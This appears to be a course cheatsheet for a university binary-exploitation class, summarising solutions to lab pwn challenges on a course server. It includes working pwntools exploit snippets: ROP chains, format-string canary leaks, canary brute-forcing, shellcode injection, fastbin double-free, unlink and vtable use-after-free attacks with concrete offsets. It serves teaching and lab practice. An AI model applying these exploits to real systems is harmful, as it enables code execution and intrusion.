# SNH Binary Exploitation Cheatsheet

Quick-reference for the **System and Network Hacking** (Lettieri, UniPi) pwn challenges.
Theory: `part-2.pdf` (Ch.7 Code Injection, Ch.8 Format Strings, Ch.9 Code Reuse/ROP/ASLR/PIE, Ch.10 Heap).
Solutions grounded in the `exploit.py` scripts under `bof/` and `heap/`.

Server: `lettieri.iet.unipi.it`. Every challenge is a **forking server** (`fork()` per connection) → ASLR/canary/PointerGuard secrets are **identical across children**, so a leak from one connection is reusable, and canaries can be brute-forced byte-by-byte.

---

## 0. Decision table — "what do I do against each protection?"

| checksec says | Meaning | Attack |
|---|---|---|
| **No NX / RWX stack or heap** | data is executable | Inject **shellcode** + jump to it (`stack4.5`, `stack5`, `stack5a`, `myheap0`) |
| **NX enabled** | can't run injected bytes | **Code reuse**: ret2func / ret2libc / **ROP** |
| **No PIE** (binary at fixed addr) | binary gadgets/PLT/GOT fixed | ROP with binary gadgets; GOT entries are fixed → easy libc leak (`aslr0/1`, `rop1/2`) |
| **PIE / ASLR** | everything randomized | Need a **leak first** (see §2), then rebase |
| **Partial RELRO** | `.got.plt` writable | Overwrite a GOT entry (`myheap1`, `myheap2`, `objects1`) |
| **Full RELRO** | GOT read-only | Target writable function ptrs: `__free_hook`, `__exit_funcs`/`_dl_fini`, C++ vtable ptr (`myheap1c/d`, `objects1/2`) |
| **Stack canary** | overflow of saved RIP detected | **Leak** canary (format str / OOB read) or **brute-force** it, then preserve it in the payload (`canary0`, `canary2`) |
| **Pointer Guard** | `atexit`/mangled ptrs encrypted | Can't forge mangled ptr → use `__free_hook` instead (not mangled) (`myheap1d`) |

**Mitigation ladder of the challenge set** (each step adds one protection):
`myheap1` (Partial RELRO) → `myheap1b` (+ double-free check) → `myheap1c` (+ Full RELRO) → `myheap1d` (+ Pointer Guard).
`objects1` (UAF basics) → `objects2` (all of the above + PIE + ASLR).

---

## 1. Universal workflow

```python
from pwn import *
context.binary = ELF("./chal", checksec=False)   # sets arch/os
context.arch = "amd64"; context.os = "linux"
p = remote("lettieri.iet.unipi.it", PORT)        # or process("./chal")
```

**Find the offset to saved RIP:** `p.sendline(cyclic(200, n=8))`, crash in gdb, `cyclic_find(value, n=8)`.
**Find gadgets:** `ROPgadget --binary ./chal | grep 'pop rdi'` or `ropper -f ./chal`.
**Find a string:** pwndbg `search -t string "flag.txt"`.
**Find a libc offset:** `nm -D ./libc.so.6 | grep listen` / `readelf -s libc.so.6`.
**One-gadget:** `one_gadget ./libc.so.6` (note the `r12/rsi/rdx == NULL` constraints).

**Calling convention (SysV x86-64):** `rdi, rsi, rdx, rcx, r8, r9` → args 1-6. Syscall number in `rax`, `syscall` insn.
Stack must be **16-byte aligned** before a `call` into libc (`movaps` crashes otherwise → add a bare `ret` gadget to realign).

### Remote libc-page quirk (important for this server)
On the remote host the `[vvar_vclock]` page (`0x2000` bytes) that exists locally is **absent**, so libc sits `+0x2000` higher. Scripts add `+ 0x2000` to the local libc base / absolute libc addresses when going remote (`rop2`, `rop3`, `myheap1c`, `myheap1d`, `objects1`). Local offsets *within* libc are unchanged.

---

## 2. Leaking addresses — the full trick catalogue

This is the heart of defeating ASLR/PIE. Goal: turn a read/write primitive into a known runtime address, then `base = leaked - known_offset`.

### Trick A — Call `write`/`puts`/`fwrite` on a GOT entry (no-PIE binary)
GOT entries of already-resolved functions hold `libc_base + func_off`. With a non-PIE binary, GOT and PLT are at fixed addresses. Build a ROP chain that prints a GOT slot:
```python
# aslr0: write(1, listen@got, 8) using a binary 'write' wrapper
payload  = b"A"*offset
payload += p64(pop_rsi_r15) + p64(listen_got) + b"B"*8   # rsi = ptr to leak, r15 junk
payload += p64(write_child)                              # rdi already = 1 (fd) in that func
leak = u64(p.recvn(8)); libc_base = leak - 0xfefa0       # 0xfefa0 = listen offset in libc
```
Then send a **second** connection with a full `execve("/bin/sh")` ROP chain rebased on `libc_base`.
> You need `pop rdi; ret` to set fd=1 and `pop rsi` to set the pointer; `aslr0` reused the program's own `write(1, buf, n)` tail so only `rsi` needed setting.

### Trick B — Self-modify a GOT entry into another libc function, then leak (limited gadgets)
When you lack a clean `pop rdi` + `write` but have a **`add [r15], rdi`** style write-gadget: take an *already resolved* GOT entry (e.g. `fork@got = base+fork_off`) and add the delta to turn it into another function, then call the PLT stub:
```python
# aslr1: fork@got += (write_off - fork_off)  → fork@plt now calls write()
rdi = write_off - fork_off; r15 = fork_got
pop_rdi; diff ; pop_rsi_r15; fork_got(rsi=buf); fork_got(r15=target) ; add_[r15]_rdi
pop_rdi; 1 ; fork_plt            # now write(1, fork_got, ...) leaks libc
libc_base = leak - write_off
```

### Trick C — Leak PIE base from a stale/return pointer on the stack (OOB read)
If a function writes out a fixed-size buffer that still contains a **saved return address** into the binary, read it and subtract its known offset:
```python
# aslr2 step1: echo() writes 128 bytes, bytes[56:64] = memcpy's return addr inside do_stuff
memcpy_return = u64(leak[56:64])
pie_base = memcpy_return - 0x12e9          # offset of that ret in the PIE binary
```
Then (step2) do a **PIE-rebased** ROP `write(1, got, 8)` to leak libc, (step3) ret2libc for shell.

### Trick D — Heap read primitive (fastbin dup → arbitrary read)
Use a double-free/fastbin-dup (see §5) to make `malloc()` return a chunk overlapping a GOT entry, then use the program's **search/print** command to read it:
```python
# myheap2: point a key at accept@got-16, 'search' it → leak accept(), libc_base = leak - 0xfeda0
accept_got = 0x4032b8 - 16
# ...fastbin dup so a key's data pointer == accept_got... then 's'earch the key
leak_accept = u64(p.recvn(8)); libc_base = leak_accept - 0xfeda0
```

### Trick E — Leak PIE base from a C++ vtable pointer (UAF)
C++ objects start with a vtable pointer into `.data.rel.ro` of the **binary**. Free an object, reallocate its memory as a readable buffer overlapping the vtable ptr, read it:
```python
# objects2 step1
vptr = u64(leak)
pie_base = vptr - (0x7c78 + 16)   # _ZTV8Derived1 symbol value; +16 to skip RTTI header
```
> The vtable symbol `_ZTVnClass` points **16 bytes before** the real function-pointer table (RTTI fields). Always `+16`.

### Trick F — Format-string leak (`%N$p`) to read stack/canary
`printf(buf)` with attacker-controlled `buf` leaks any stack slot:
```python
# canary0
p.sendline(b"%69$p")                       # 69th stack qword = canary
canary = int(p.recvline().split(b"0x")[1], 16)
```

### Key offset reminders
`base = leaked_addr - offset_of_that_symbol_in_its_module`. Offsets seen in these solutions (this libc):
`listen 0xfefa0` · `accept 0xfeda0` · `write 0xeef20` · `fork 0xcb470` · `system 0x48e50` · one-gadget `0xcbd20` · `execlp 0xcbb20` · `pop rdx;ret 0xcb1cd` · `pop rsi;ret 0x2890f` · `mov [rsi],rdi;ret 0x118aad` · `pop rcx;pop rbx;ret 0xe4e1a`.

---

## 3. Shellcode notes (NX-off challenges)

```python
shellcode = asm(shellcraft.sh())                       # amd64 execve /bin/sh, ~48 bytes, no null/newline
shellcode = asm(shellcraft.setregid()) + asm(shellcraft.sh())  # drop egid first (setgid binaries)
```
- `shellcraft.sh()` builds `argv`/strings on the stack and pushes ~**6 qwords (48 B)** *below* RSP while running → **leave ≥48 B of scratch** after the shellcode or it overwrites itself.
- Avoid `0x0a` (newline) bytes when the read is `gets()`; the pre-built shellcode is already newline/null-free.

### Jumping to shellcode on the stack when you must guess the address
- **NOP-sled**: prepend `asm('nop')*n`, aim anywhere in the sled → tolerates address drift.
- **Put shellcode *after* saved RIP**: then stack-top is above it, push instructions won't clobber it (`stack5` method 1).
- **Brute-force the stack address** (ASLR-off, forking server keeps mapping stable): iterate guesses, test with `echo PWNED`:
```python
# stack5a: step 16 through the [stack] mapping, each try is a fresh connection
for base_addr in range(0x7ffffffff000, 0x7ffffffde000, -16):
    target = base_addr - total_size
    p = remote(host, 4405); p.sendline(payload + p64(target)); p.sendline(b"echo PWNED1337")
    if b"PWNED1337" in p.recvline(timeout=0.3): p.interactive()
```

---

## 4. Stack / BOF challenges

| Chal | Bug | Mitigations off | Technique | Offset |
|---|---|---|---|---|
| **stack1** | overflow of local, arg via `argv` | all | overwrite an `int` var with magic `0x496c5962` | 64 |
| **stack2** | overflow, input from **env var** | all | same, value via `ExploitEducation` env | 64 |
| **stack3** | overflow | all | overwrite saved RIP → `printflag` symbol | 64 |
| **stack4 / 4a** | overflow | all | ret2func `printflag` (offsets 88 / 72) | 88/72 |
| **stack4.5** | `gets` + RWX `gbuf` | NX off | copy shellcode into `gbuf`, ret to `gbuf` | 136 |
| **stack5** | `gets`, shellcode on stack | NX off, ASLR off | ret to stack shellcode (addr from gdb) | 136 |
| **stack5a** | `gets`, networked | NX off, ASLR off | NOP-sled + shellcode, **brute-force** stack addr | 136 |
| **canary0** | `printf(buf)` **and** `gets` | — | format-str leak canary → overflow preserving canary → ret to `0x401282` | 504 |
| **canary2** | `fread(buf,len)` len-controlled | — | **brute-force** canary byte-by-byte (detect "stack smashing") → overflow | 504 |

### Canary payload shape (both canary chals)
```python
payload  = b"A"*offset
payload += p64(canary)   # exact leaked/brute-forced canary — must match
payload += b"A"*8        # saved RBP
payload += p64(target)   # saved RIP
```
### Canary brute-force (no leak primitive — `canary2`)
Canary's low byte is always `\x00`. Fix it, then try all 256 values for each next byte; the correct byte does **not** trigger `*** stack smashing detected ***`. Forking server ⇒ canary constant across tries.
```python
canary = b"\x00"
for pos in range(1,8):
  for i in range(256):
    r = send(b"A"*504 + canary + bytes([i])); 
    if b"stack smashing" not in r: canary += bytes([i]); break
```

### ASLR challenges (defeat ASLR + leak libc, then ret2libc)
| Chal | Port | Leak trick | Notes |
|---|---|---|---|
| **aslr0** | 4440 | **Trick A**: `write(1, listen@got, 8)` via binary gadgets | 2 connections; `mkrop()` builds execve chain |
| **aslr1** | 4441 | **Trick B**: `add [r15], rdi` to morph `fork@got`→write, then leak | needs the `add qword [r15], rdi` gadget in `usefulGadgets()` |
| **aslr2** | 4442 | **Trick C** (leak PIE from stack) → **Trick A** (leak libc) → ret2libc | 3 stages; input length controlled via `myatoi` |

All three reuse `aslr_common.mkrop(pad, libc_base)` — a Ropper-generated `execve("/bin/sh", 0, 0)` chain, rebased onto the leaked `libc_base`.

---

## 5. Heap challenges

### 5.1 `myheap0` — classic `unlink()` / off-by-one (RWX heap, ASLR off)
Off-by-one in `read(0,a,s+1)` overwrites the low byte of chunk **b**'s size field → clears `PREV_INUSE` → `free(b)` coalesces backward and runs the old `unlink()` macro on attacker data:
```
FD->bk = BK ;  BK->fd = FD     ⇒  *(f+24)=b ;  *(b+16)=f
```
Choose `f = &GOT[puts] - 24`, `b = a + 16` so the first write lands `a+16` into `GOT[puts]`. Put a `jmp shellcode` at `b` (the second write clobbers `b+16`), real shellcode after, pad to b's header, set fake prev_size/prev_inuse.
```python
fd = p64(put_got - 0x18); bk = p64(chunk_a + 0x10)
shellcode = asm("jmp shellcode;"+"nop;"*24+"shellcode:") + asm(shellcraft.sh())
payload = fd + bk + shellcode + asm("nop")*(size-24-len(shellcode)) + p64(0x110) + b"\x10"
```
> Dead on modern systems: NX (can't exec writable mem) + `unlink` integrity checks (`p->fd->bk==p`).

### 5.2 Fastbin double-free (dup) — the core heap primitive
Double-free a fastbin-sized chunk → loop in the fastbin list. Then:
1. `malloc()` → returns `c`; write **`target-16`** into its user data (overwrites `fd`).
2. `malloc()` → returns `c` again; `target-16` copied into fastbin head.
3. `malloc()` → returns **`target`**. Now writes to it hit arbitrary memory.
Classic allocation order to get `target` as a live chunk: `a(key); free(key); free(key); malloc→write fd=target-16; malloc; malloc→target`.

| Chal | Port | Added protection | Target overwritten | Payload to get shell |
|---|---|---|---|---|
| **myheap1** | 4461 | Partial RELRO | `free@got` → `system@plt` | put `"/bin/sh"` in another chunk, `free` it |
| **myheap1b** | 4467 | **double-free check** | same | bypass check: `free(A); free(B); free(A)` (not twice in a row) |
| **myheap1c** | 4468 | **Full RELRO** | `_dl_fini` ptr in `__exit_funcs` list | malloc→that, write a **one-gadget** (`execve`), trigger via `q`/exit |
| **myheap1d** | 4466 | **+ Pointer Guard** | `__free_hook` → `system` | `__free_hook` is *not* mangled; free a `"/bin/sh"` chunk |
| **myheap2** | 4462 | Full + ASLR, has `search` | leak via read then `free@got`→`system` | **Trick D** leak (`accept@got`) → rebase → dup again for shell |

Key recurring idea: **Full RELRO removes the GOT as a target**, so you pivot to other writable code pointers:
- `__free_hook` / `__malloc_hook` — plain pointers, not mangled → easiest when present (`myheap1d`).
- `__exit_funcs` → `_dl_fini` — reached on program exit; needs a one-gadget because you can't also control args (`myheap1c`).
- **Pointer Guard** only protects `atexit`-style mangled pointers (`ptr ^ fs:[0x30]` then `rol 17`); it does **not** protect `__free_hook`.

Bypass for the double-free integrity check (`free()` aborts if chunk is already fastbin head): interleave a second chunk —
```python
free(A); free(B); free(A)   # A is no longer the head when freed the 2nd time
```

### 5.3 `myheap1c` / `myheap1d` concrete targets (remember the `+0x2000` remote shift)
```python
# 1c (Full RELRO): overwrite _dl_fini entry in exit-handler list with a one-gadget
_dl_fini      = 0x7ffff7fa71b8 - 16 + 0x2000
execve_gadget = 0x7ffff7e9f618       + 0x2000   # one_gadget
# 1d (+Pointer Guard): __free_hook = system
free_hook  = 0x7ffff7fc70a8 - 16 + 0x2000
system     = 0x7ffff7e44e50      + 0x2000
```

### 5.4 `objects1` / `objects2` — C++ use-after-free on the vtable pointer
A freed `Base*` object is reallocated as a plain key buffer you control. Overwrite the object's **vtable pointer** to point at a fake vtable (another key buffer) whose first slot is a **one-gadget**; then `useobj` calls `b->foo()` → your gadget.
```
object A (freed) ── realloc as key B ──▶ B[0..8] = &C   (fake vptr)
                                         C[0..8] = one_gadget
useobj(A)  →  (*A.vptr)()  →  one_gadget   # shell
```
- **objects1**: ASLR on but no PIE-leak needed beyond libc; `one_gadget = 0xcbd20 + libc_base(+0x2000)`.
- **objects2**: everything on. Must leak twice first:
  1. **Trick E** vtable read → `pie_base`.
  2. fastbin-dup a key over `listen@got` (`pie_base + 0x7f68 - 16`), `search` → libc leak → `libc_base`.
  3. UAF vtable overwrite → one-gadget. (3 separate connections; secrets stable across forks.)

---

## 6. ROP recipes (NX on, reuse code) — `rop1/2/3`

| Chal | Port | Idea | Key gadgets |
|---|---|---|---|
| **rop1** | 4491 | `catfile("flag.txt")` — string already in binary | `pop rdi; ret` → `&"flag.txt"` → `catfile` |
| **rop2** | 4492 | string not in binary → **write it** to a RW page, then call `catfile` | `pop rsi;pop r15`, `pop rdi`, libc `mov [rsi],rdi;ret` |
| **rop3** | 4493 | no shell allowed remotely → `execlp("cat","cat","flag.txt",0)` | write "flag.txt" to RW page, set `rdi/rsi/rdx/rcx`, call libc `execlp` |

### Writing a string into memory with a `mov [rsi], rdi; ret` gadget
```python
payload += p64(pop_rsi_r15) + p64(dst) + b"B"*8    # rsi = where to write
payload += p64(pop_rdi)     + b"flag.txt"          # rdi = 8 bytes to write
payload += p64(mov_rsi_rdi)                         # *dst = "flag.txt"
# repeat with dst+8 / b"\x00"*8 to null-terminate
```
- Find a **writable, aligned** scratch region from program headers (`readelf -Wl`): a RW `LOAD` segment is page-aligned (`0x1000`), so unused space *before* the section start (e.g. `0x403230 - 0x230`) is writable (`rop3`).
- **`rop3` why `execlp` not `system`**: remote has no usable `/bin/sh` and `execlp` searches `$PATH` (no absolute path needed for `cat`). Args: `rdi=file, rsi=argv0, rdx=argv1(flag.txt), rcx=NULL`.

---

## 7. Fast gotchas checklist

- **Forking server** → leaked canary / ASLR / PtrGuard key reuse across connections; canary brute-force is viable.
- **Remote libc is `+0x2000`** vs local (missing `[vvar_vclock]` page). Shift absolute libc addresses, not intra-libc offsets.
- **Stack alignment**: segfault inside libc (`movaps`)? Insert a lone `ret` gadget before the call.
- **one_gadget constraints** must hold (`r12/rsi/rdx == NULL`) at the jump — pick the one that fits your register state.
- **`pop rsi; pop r15`** is common (no bare `pop rsi; ret`): always supply the junk `r15` qword.
- **Full RELRO ⇒ don't target GOT**; use `__free_hook` (unmangled) or exit handlers (one-gadget) or vtable ptrs.
- **Partial RELRO / no PIE ⇒ GOT overwrite** is the simplest win.
- `buf[n]='\0'` after an `n`-byte read lets you request odd sizes to hit a specific fastbin (`myheap1`).
- Add small `sleep(0.2)` between sends to the networked heap servers so each command is processed separately.
